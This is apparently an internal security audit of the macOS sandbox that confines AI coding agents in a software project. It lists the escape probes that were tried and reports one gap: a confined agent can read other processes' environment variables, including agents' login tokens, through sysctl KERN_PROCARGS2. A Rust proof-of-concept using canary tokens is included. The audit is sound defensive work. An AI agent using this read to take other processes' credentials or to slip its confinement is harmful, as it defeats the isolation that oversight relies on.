# Evidence audit of macOS confinement (t-4649)

Date: 2026-12-09. Baseline: `123c8b996` (the profile as built by `crates/agora-platform/src/macos.rs`, `build_profile`). Roadmap: M1.5,
review debt. Machine: the Mac, macOS 27.2.

## Scope and method

The question was whether an agent confined by the Seatbelt profile ([ADR-0047](../adr/0047-agent-sandboxing-with-os-profiles.md),
[threat model](../security/threat-model.md) T8, T16, T29, T99) can:
- write outside its folders;
- read secrets: `~/.ssh`, the node's keys, the keychain files, other agents' folders;
- reach other unix sockets;
- reshape its own profile.

Each candidate was also tried through symlinks, `/var` vs `/private/var`, APFS case and `..`.

Method:
- Every probe ran through `agora_platform::start_piped`, the adapter path. Terminals build the same profile.
- The layout mirrors the node's: a node home in `deny`, the agent's worktree below it in `reopen` and `write`, `/dev`, and
  `confine_sockets`.
- Probes used canary files, canary processes and a disposable keychain. No node and no real agent was used, and no real secret was
  read.
- The evidence files are in the ignored `.temp_files/t4649/` folder on the Mac (harness, ledger, proof). The proof's source is below.

| Area | Result |
| --- | --- |
| Writes | Outside the write folders refused, through a symlink too. A hard link of an outside file into the worktree refused. Moving a closed folder away refused, by its name and by a case variant. |
| Reads below a closed folder | Refused by every spelling tried: `./`, `x/..`, `../` from the worktree, APFS case (`HOME`, `Secret.TXT`, `WT/B`), the firmlink `/System/Volumes/Data/...`, `/var` and `/private/var` for a temp-folder deny, and a symlink the agent made, case variant included. Another agent's worktree below the same home: contents and listing refused. The agent's own worktree is readable (control). |
| Metadata | Extended attributes of an outside file refused. `stat` works, by design ("metadata stays readable", T8). |
| Sockets and processes | A unix socket outside the allow-list is refused; the agent's own socket connects (control). Signals outside the sandbox refused (G017). `ps` does not start. `launchctl submit` of a job that writes outside is refused, and nothing was written. |
| Acting through the system | `pbpaste` refused (T16). A nested `sandbox-exec -p '(allow default)'` fails with `sandbox_apply: Operation not permitted`. Spotlight content search finds nothing it may not read; the same search unconfined found the canary. `qlmanage` does not start. |
| Keychain | A disposable keychain in a closed folder, holding an item any app may read (`-A`): a confined `security find-generic-password` by its path answers "item could not be found"; unconfined, it returns the canary. The login keychain in `~/Library/Keychains` is closed the same way. |
| Its own profile | The profile is an argument (`sandbox-exec -p`), not a file. Its inputs (policy, manifests) live in the node's home, closed above, and the #545 link checks refuse a link the agent made where it may write. Checked by reading. |
| Other processes' environment | **Readable: F1802.** |

## F1802. A confined agent reads other processes' environment

**What happens.** A confined agent reads the environment and arguments of every process of its user that is not one of Apple's
platform binaries, through `sysctl(KERN_PROCARGS2)`. That includes:
- the node;
- another agent;
- the login [ADR-0084](../adr/0084-a-confined-agent-gets-its-login-from-a-secret-the-node-holds.md) hands one kind in its environment
  and scrubs from the others.

ADR-0084's context named this read and left it "not measured here"; this round measures it.

**Proof and controls.** The proof starts an unconfined canary process with a token in its environment. It then runs a reader under the
node's profile. Three runs, all exit 1, with the same output:

```
precondition, unconfined read of the canary: found
control 1, confined read of a file below the closed home: refused (ok)
control 2, confined read of its own arguments: rc 0 (found)
EXPECTED: a confined agent cannot read another process's environment (rc 1 or 2)
ACTUAL:   rc 0 (found)
PROBLEM CONFIRMED
```

**Why the profile cannot close it.** No Seatbelt operation governs this sysctl. Each profile below was run with
`sandbox-exec -p '(version 1)(allow default)<rule>'`, and the canary was still read:
- `(deny sysctl-read)`
- `(deny sysctl*)`
- `(deny sysctl-read (sysctl-name "kern.procargs2"))`
- `(deny process-info*)`
- `(deny process-info*)(allow process-info* (target same-sandbox))`
- `(deny process*)` with exec and fork allowed back

What the kernel does instead:
- It answers for any process of the same user.
- Only Apple's platform binaries are hidden: `/bin/sleep` returned 34 bytes and no environment.
- Hardened runtime does not hide a process: an ad-hoc `-o runtime` canary was read. The installed codex and node are runtime-signed;
  the node's `agora` binary is ad-hoc signed.

**Outcome.**
- No change in this scope can close it.
- T29 and T8 now say it.
- [ADR-0162](../adr/0162-on-macos-a-login-reaches-its-agent-by-descriptor-not-in-the-environment.md) (Proposed) asks the maintainer
  whether a login should reach its agent by descriptor on macOS.
- Linux (Landlock's ptrace scoping is expected to refuse `/proc/<pid>/environ` across domains) and Windows are measured in t-4668.
  Linux, measured: refused, so this is a macOS gap there ([the Linux record](2026-12-09-evidence-audit-linux-proc-environ.md)).
- Severity: medium. It is a read across agents, and confinement is expected to stop it. The token is one revocable login (T29).

### The proof (kept so a fix can flip it)

It is built as a bin of a scratch crate that has `agora-platform` (by path) and `libc` as dependencies. It prints
`PROBLEM NOT REPRODUCED` and exits 0 once a confined agent can no longer read the canary.

```rust
//! t-4649 F1802: on macOS a confined agent reads the environment of another process of the same user (another agent's token, the
//! node's) through sysctl KERN_PROCARGS2. Built as a bin of .temp_files/t4649 (agora-platform by path).
//!   prove_F1802            run the proof
//!   prove_F1802 canary     the unconfined process holding the token (internal)
//!   prove_F1802 read P N   exit 0 when KERN_PROCARGS2 of P holds N, 1 when not, 2 when the call is refused (internal)
use std::io::Read;
use std::process::{Command, Stdio};

const TOKEN: &str = "T4649_CANARY_TOKEN=f1802-envcanary";

fn read_args(pid: i32, needle: &str) -> i32 {
    let mut mib = [libc::CTL_KERN, libc::KERN_PROCARGS2, pid];
    let mut buf = vec![0u8; 1 << 20];
    let mut size = buf.len();
    // SAFETY: mib and buf are live for the call, size is buf's length.
    let rc = unsafe { libc::sysctl(mib.as_mut_ptr(), 3, buf.as_mut_ptr().cast(), &mut size, std::ptr::null_mut(), 0) };
    if rc != 0 {
        println!("sysctl refused: {}", std::io::Error::last_os_error());
        return 2;
    }
    if buf[..size].windows(needle.len()).any(|w| w == needle.as_bytes()) {
        println!("found");
        0
    } else {
        println!("not found ({size} bytes)");
        1
    }
}

fn confined(root: &std::path::Path, me: &std::path::Path, args: Vec<String>) -> (i32, String) {
    let sb = agora_platform::Sandbox {
        write: vec![root.join("home/wt/a"), "/dev".into()],
        reopen: vec![root.join("home/wt/a")],
        deny: vec![root.join("home")],
        read: vec![me.parent().unwrap().to_path_buf()],
        sockets: vec![root.join("home/wt/a")],
        confine_sockets: true,
        ..Default::default()
    };
    let s = agora_platform::PipedStart {
        program: me.into(),
        args: args.into_iter().map(Into::into).collect(),
        env: vec![("PATH".into(), "/usr/bin:/bin".into())],
        cwd: Some(root.join("home/wt/a")),
        sandbox: Some(sb),
    };
    let mut c = agora_platform::start_piped(&s).expect("confined start");
    drop(c.stdin.take());
    let mut out = String::new();
    c.stdout.take().unwrap().read_to_string(&mut out).unwrap();
    (c.wait().unwrap().code().unwrap_or(-1), out.trim().to_string())
}

fn main() {
    let a: Vec<String> = std::env::args().collect();
    match a.get(1).map(String::as_str) {
        Some("canary") => {
            // Holds until its stdin closes: the proof ends it, no timing involved.
            let _ = std::io::stdin().read(&mut [0u8; 1]);
            return;
        }
        Some("read") => {
            let pid = if a[2] == "self" { std::process::id() as i32 } else { a[2].parse().unwrap() };
            std::process::exit(read_args(pid, &a[3]))
        }
        Some("cat") => std::process::exit(match std::fs::read(&a[2]) { Ok(_) => 0, Err(_) => 1 }),
        _ => {}
    }
    let me = std::env::current_exe().unwrap();
    let root = std::env::temp_dir().join(format!("f1802-{}", std::process::id()));
    std::fs::create_dir_all(root.join("home/wt/a")).unwrap();
    std::fs::write(root.join("home/secret.txt"), TOKEN).unwrap();
    let root = root.canonicalize().unwrap();
    let mut canary = Command::new(&me).arg("canary").env("T4649_CANARY_TOKEN", "f1802-envcanary").stdin(Stdio::piped()).spawn().unwrap();
    let pid = canary.id() as i32;

    // Precondition: unconfined, the reader sees the canary's token (the helper works on this machine).
    let pre = read_args(pid, TOKEN);
    // Control 1: the confinement is in force: a file below the node's home stays closed to the confined process.
    let (file_rc, _) = confined(&root, &me, vec!["cat".into(), root.join("home/secret.txt").to_string_lossy().into()]);
    // Control 2: the confined reader reads its own arguments (the call itself works inside the sandbox).
    let (own_rc, own_out) = confined(&root, &me, vec!["read".into(), "self".into(), "self".into()]);
    // The case: the confined reader asks for the canary's environment.
    let (rc, out) = confined(&root, &me, vec!["read".into(), pid.to_string(), TOKEN.into()]);

    drop(canary.stdin.take());
    let _ = canary.wait();
    let _ = std::fs::remove_dir_all(&root);

    println!("precondition, unconfined read of the canary: {}", if pre == 0 { "found" } else { "NOT found" });
    println!("control 1, confined read of a file below the closed home: {}", if file_rc == 1 { "refused (ok)" } else { "READ" });
    println!("control 2, confined read of its own arguments: rc {own_rc} ({own_out})");
    println!("EXPECTED: a confined agent cannot read another process's environment (rc 1 or 2)");
    println!("ACTUAL:   rc {rc} ({out})");
    if pre != 0 || file_rc != 1 || !(own_rc == 0 || own_rc == 2) {
        println!("INVALID PROOF: a precondition or control failed");
        std::process::exit(3);
    }
    if rc == 0 {
        println!("PROBLEM CONFIRMED");
        std::process::exit(1);
    }
    println!("PROBLEM NOT REPRODUCED");
}
```

## Side effects on the Mac

- **The keychain search list.**
  - `security create-keychain` adds the keychain it makes to the user's search list.
  - The saved list was put back at once with `security list-keychains -d user -s …`. But the empty entry `""` that the list held before
    came back as the folder path `~/Library/Keychains`, which is what the command makes of `""`.
  - Neither entry is a keychain, and `login.keychain-db` is unchanged.
  - The command line cannot recreate an empty entry. To leave only the login keychain in the list:
    `security list-keychains -d user -s ~/Library/Keychains/login.keychain-db`
  - The disposable keychain itself was deleted (`security delete-keychain`).
- **A dialog.** A probe of a locked copy of the disposable keychain made `SecurityAgent` ask for its password. It was not answered, and
  the probe was ended. The copy no longer exists, so Cancel is the only answer.
- **Spotlight.** A canary folder `~/t4649-spotlight-canary` was indexed for the search probe and removed after it.

## Validation

- prove_F1802: PROBLEM CONFIRMED, exit 1, in 3 of 3 runs.
- No product code changed, so the crate tests, build and lint were not run for this round. `scripts/check-docs.sh` passed on this
  commit.
